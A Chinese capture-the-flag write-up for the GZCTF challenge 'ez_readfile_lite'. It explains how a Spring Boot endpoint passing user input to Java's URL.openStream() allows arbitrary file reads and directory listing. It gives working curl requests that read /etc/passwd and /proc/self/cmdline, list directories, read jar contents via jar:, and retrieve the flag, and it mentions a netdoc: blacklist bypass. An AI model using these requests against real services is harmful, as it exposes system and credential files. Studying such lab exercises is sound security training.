---
title: "ez_readfile_lite Writeup 题解：任意文件读取 + 目录列举（SSRF 同源）"
date: 2026-11-22
pinned: false
description: "ez_readfile_lite Writeup —— Java `URL.openStream()` 下的任意文件读取与目录列举+任意文件读取 + 目录列举（SSRF 同源）"
tags: [ctf, web, WriteUp]
categories: [web]
draft: false
cover: /hero/bg-01-s1.jpg
---

# ez_readfile_lite Writeup —— Java `URL.openStream()` 下的任意文件读取与目录列举

> 靶场：GZCTF | 题目：ez_readfile_lite | 目标：`http://172.16.229.246:34397/`
> flag：`GWHT{3Z_REAdF11e_11T3_862c1e35768e}`

---

## 一、题目信息

| 项 | 内容 |
|---|---|
| 附件 | `ez_readfile_lite.zip`（Spring Boot 源码） |
| 技术栈 | Java 8 / Spring Boot 2.6.13 / 内嵌 Tomcat |
| 端口 | 容器内 28080 |
| 入口 | `GET /file?url=` |
| 漏洞类型 | 任意文件读取 + 目录列举（SSRF 同源） |
| 前置提示 | "同样的伪协议，Java 跟 php 真的一样吗？" |

---

## 二、源码审计

整个工程只有一处漏洞，位于 `src/main/java/com/xrntkk/ez_readfile_lite/controllers/Filecontroller.java`：

```java
@RestController
public class Filecontroller {
    @RequestMapping("/file")
    public String readfile(@RequestParam("url") String url) throws IOException {
        URL myurl = new URL(url);                      // ① 按 scheme 分发
        InputStream inputStream = myurl.openStream();  // ② 真的去取
        BufferedReader reader = new BufferedReader(new InputStreamReader(inputStream));
        StringBuilder stringBuilder = new StringBuilder();
        String line;
        while ((line = reader.readLine()) != null) {
            stringBuilder.append(line).append("\n");
        }
        reader.close();
        return stringBuilder.toString();               // ③ 原文返回
    }
}
```

审计结论：

| 检查项 | 结果 |
|---|---|
| 参数绑定 | `@RequestParam("url")`，唯一用户输入 |
| 协议白名单 | 无 |
| 路径/关键字黑名单 | 无 |
| `startsWith` / `contains` 校验 | 无 |
| 输出编码 | 无，直接 `toString()` 回显 |

**输入不经任何检查直达 `new URL()`，等于把 JDK 的协议处理器整个开放给外部。** 其余文件（`application.properties` 仅一行 `server.port=28080`、`pom.xml` 仅 `spring-boot-starter-web`、前端 `index.html` / `app.js`）均无漏洞，`pom.xml` 也证明未引入 actuator，不存在 `/actuator/env` 那条路。

---

## 三、关键突破：`file:` 协议可以列目录

这是本题唯一也是最重要的知识点。

### 3.1 现象

```
GET /file?url=file:///            →  返回根目录全部条目
GET /file?url=file:///app/        →  ez_readfile_lite-0.0.1-SNAPSHOT.jar
```

**`file:` 协议读目录没有抛异常，而是直接返回了一份文件名列表。**

### 3.2 原因

`URL.openStream()` 对 `file:` 协议最终落到 JDK 内部实现 `sun.net.www.protocol.file.FileURLConnection`。该实现在 `getInputStream()` 里判断目标是否为目录（`isDirectory()`）：

- 是普通文件 → 返回文件字节流
- **是目录 → 不抛异常，而是生成一份目录条目列表流返回**

对比另一种同样"打开目录"的写法：

| 写法 | 目标为目录时 |
|---|---|
| `new FileInputStream("/app")` | 抛 `FileNotFoundException: /app (Is a directory)` |
| `new URL("file:///app/").openStream()` | **成功，返回文件名列表** |

**同样打开一个目录，走 `FileInputStream` 会失败，走 `URL.openStream()` 却成功。** 这是白盒审计中最容易漏判的点——只看到"文件读取"，没想到它自带"目录列举"。

### 3.3 对攻击链的意义

因为能列目录，**整个解题过程不需要猜测任何路径**。这也是它和前一类题的根本区别：

| 若不能列目录 | 本题实际情况 |
|---|---|
| 只能对 `/flag`、`/app/flag` 等做有限枚举 | 一次 `file:///` 拿到根目录，直接看到目标文件名 |
| 需要依赖"部署惯例"推理 | 完全依赖服务端真实返回 |

---

## 四、完整攻击链

### 步骤 1：读 `/etc/passwd`，确认可读性与运行身份

```bash
curl -s -G --data-urlencode "url=file:///etc/passwd" http://172.16.229.246:34397/file
```

关键行：

```
myspring:x:999:999::/app:/bin/sh
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
```

| 字段 | 值 | 结论 |
|---|---|---|
| 用户名 | `myspring` | 出题人手动创建的服务账号 |
| UID | `999` | Docker 服务账号典型区间 |
| 家目录 | `/app` | 应用工作目录确证 |
| shell | `/bin/sh` | 可登录 shell |
| `_apt` 用户 | 存在 | **基础镜像是 Ubuntu**（Debian 无此用户） |

> 技巧：`/etc/passwd` 除了确认可读，还能反推基础镜像。`_apt` 出现即 Ubuntu；若整个文件只有 root/bin/daemon/nobody 寥寥几行，则为 Alpine。

### 步骤 2：读 `cmdline`，拿到 jar 绝对路径

```bash
curl -s -G --data-urlencode "url=file:///proc/self/cmdline" http://172.16.229.246:34397/file
```

```
java -Xmx512m -jar /app/ez_readfile_lite-0.0.1-SNAPSHOT.jar
```

参数间以 `\0` 分隔，读出来会粘成一行，属正常现象。这一步的价值是**拿到 jar 的精确文件名**，为 `jar:` 协议铺路（见第六节）。

> 注意：`/proc/self/` 中的 `self` 指**服务端 JVM 进程**，不是客户端。

### 步骤 3：列根目录，直接看到目标文件名

```bash
curl -s -G --data-urlencode "url=file:///" http://172.16.229.246:34397/file
```

```
.dockerenv
app
bin
boot
dev
etc
fla4444aaaaaaaggggggggggggggg
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
```

目标文件 `fla4444aaaaaaaggggggggggggggg` 就在根目录。命名方式为在 `flag` 中插入大量重复字符，与同一靶机的信息泄露题（`fl444444444444g.php`）出题风格一致。

### 步骤 4：读取 flag

```bash
curl -s -G --data-urlencode "url=file:///fla4444aaaaaaaggggggggggggggg" http://172.16.229.246:34397/file
```

```
GWHT{3Z_REAdF11e_11T3_862c1e35768e}
```

---

## 五、结果判定：如何区分"不存在"与"无权限"

本题 Spring Boot 未开启 `server.error.include-message`，任何 `IOException` 都统一返回：

```json
{"timestamp":"...","status":500,"error":"Internal Server Error","path":"/file"}
```

报错原文被吞掉，无法从文字区分 `FileNotFoundException` 与 `AccessDeniedException`，但可用**响应形态**反推：

| 响应 | 含义 |
|---|---|
| 返回文件内容 | 存在且可读 |
| 返回 500 | 不存在，或存在但当前账号无权限 |
| **返回空字符串（200，内容为空）** | 目录存在、可进入，但里面没有条目 |

实测对照：

| 路径 | 响应 | 判定 |
|---|---|---|
| `file:///home/` | 200，空 | 存在且可读，空目录 |
| `file:///opt/`、`/srv/`、`/var/tmp/` | 200，空 | 同上 |
| `file:///root/` | 500 | 存在但权限 700，`myspring` 进不去 |
| `file:///proc/self/maps` | 500 | proc 虚拟文件读取异常 |
| `file:///app/` | 200，列出 jar | 可读目录 |

> 因此「`/root/` 返回 500」不代表路径猜错，而是**路径正确但权限不足**。这是判断时最容易误判的一类。

---

## 六、延伸：`jar:` 协议（提示的另一半答案）

前置提示「同样的伪协议，Java 跟 php 真的一样吗」有两层含义。

### 第一层：协议名不同

| 语言 | 读压缩包内成员 | 读文件 |
|---|---|---|
| PHP | `phar://` / `zip://a.zip#inner` | `php://filter/convert.base64-encode/resource=...` |
| Java | **`jar:file:///x.jar!/inner`** | `file:///path`（明文直读，无需编码包装） |

### 第二层：同协议，行为也不同

| 操作 | PHP | Java |
|---|---|---|
| 读目录 | `file_get_contents('/app/')` 失败（`Is a directory`） | `new URL("file:///app/").openStream()` **成功返回列表** |
| 读文件 | 需 `php://filter` 做编码包装 | `file:` 直接返回明文 |

**`php://filter` 在 Java 里根本不存在**——它不是标准协议，只是 PHP 的 stream wrapper 注册的一个 scheme。换成 Java 后应直接使用 `file:`，而不是寻找"等价写法"。

### `jar:` 实测

```bash
# 读 jar 内配置，验证协议可用
curl -s -G --data-urlencode \
  "url=jar:file:///app/ez_readfile_lite-0.0.1-SNAPSHOT.jar!/BOOT-INF/classes/application.properties" \
  http://172.16.229.246:34397/file
```

```
server.port=28080
```

`!/` 是 Java 的"包内分隔符"，作用等同于 PHP `zip://` 里的 `#`。Spring Boot 打包后，`src/main/resources/*` 全部落在 `BOOT-INF/classes/` 下，因此包内路径都要带这个前缀。

> 本题 flag 不在 jar 内，`jar:` 未参与最终利用。但它是同类题的常见变体：当 flag 被打进 `resources/` 时，文件系统上"看不见"这个文件，只能用 `jar:` 读。

---

## 七、踩坑记录（供复盘）

| 错误判断 | 实际情况 | 教训 |
|---|---|---|
| "`file:` 协议不能列目录，必须猜路径" | 可以列，`file:///` 直接返回根目录 | **JDK 的 `URL.openStream()` 与 `FileInputStream` 行为不同**，不要用后者推断前者 |
| "cmdline 显示 jar 在 `/app`，所以 flag 也在 `/app`" | jar 位置与 flag 位置无因果关系 | 已确证的只是"`/app` 存在"，不能外推 |
| "按惯例枚举 `/flag`、`/app/flag`" | 全部不存在，flag 在根目录且文件名变形 | 能列目录时不应枚举；枚举是不可证伪的低效手段 |
| 相信 `environ` 中的 `GZCTF_FLAG` | 值为 `not_flag` | 平台静态 flag 占位，属故意设置的陷阱 |

---

## 八、知识点清单

| 序号 | 知识点 | 要点 |
|---|---|---|
| 1 | `new URL(url).openStream()` | 按 scheme 分发到 JDK 内置 handler，协议由用户完全控制 |
| 2 | `file:` 协议三斜杠 | `scheme://authority/path`，file 的 host 必须为空，故 `file:///path`；`file:/path` 等效 |
| 3 | **目录列举** | `FileURLConnection.isDirectory()` 分支返回列表，不抛异常 |
| 4 | `jar:` 协议 | `jar:file:///x.jar!/BOOT-INF/classes/xxx`，`!/` 为包内分隔符 |
| 5 | `netdoc:` | `file:` 的等价别名，由同一 handler 注册，可绕只拦 `file` 的黑名单 |
| 6 | `/proc/self/*` | `self` = 服务端 JVM 进程；`cmdline`、`environ`、`cwd`、`root` 均为已知名的确定信息源 |
| 7 | `/etc/passwd` 的额外用途 | 反推基础镜像（`_apt` → Ubuntu）、确认运行身份与家目录 |
| 8 | `GZCTF_FLAG` | GZCTF 平台注入，静态题固定为 `not_flag`，非真 flag |
| 9 | 响应形态判读 | 500 = 不存在/无权限；200 空 = 空目录 |
| 10 | 语言差异 | 伪协议是运行时注册的 scheme，非 RFC 标准，跨语言不可移植 |

---

## 九、汇总表

| 项目 | 内容 |
|---|---|
| 题目 | ez_readfile_lite（GZCTF） |
| 目标 | `http://172.16.229.246:34397/` |
| 源码 | `D:\wa\web\ez_readfile_lite.zip` |
| 漏洞文件 | `Filecontroller.java`（第 15–28 行） |
| 漏洞点 | `new URL(url).openStream()`，零校验 |
| 入口参数 | `url` |
| 利用协议 | `file:`（`/` 结尾可列目录） |
| 关键请求 | `GET /file?url=file:///` |
| flag 路径 | `/fla4444aaaaaaaggggggggggggggg` |
| flag | `GWHT{3Z_REAdF11e_11T3_862c1e35768e}` |
| 运行身份 | `myspring`（UID 999） |
| 基础镜像 | Ubuntu + openjdk-8 |
| 核心知识点 | Java `URL.openStream()` 对目录返回列表，非抛异常 |
| 一句话总结 | Java 任意文件读取题，第一个请求应当是 `file:///` 而不是 `file:///etc/passwd` |
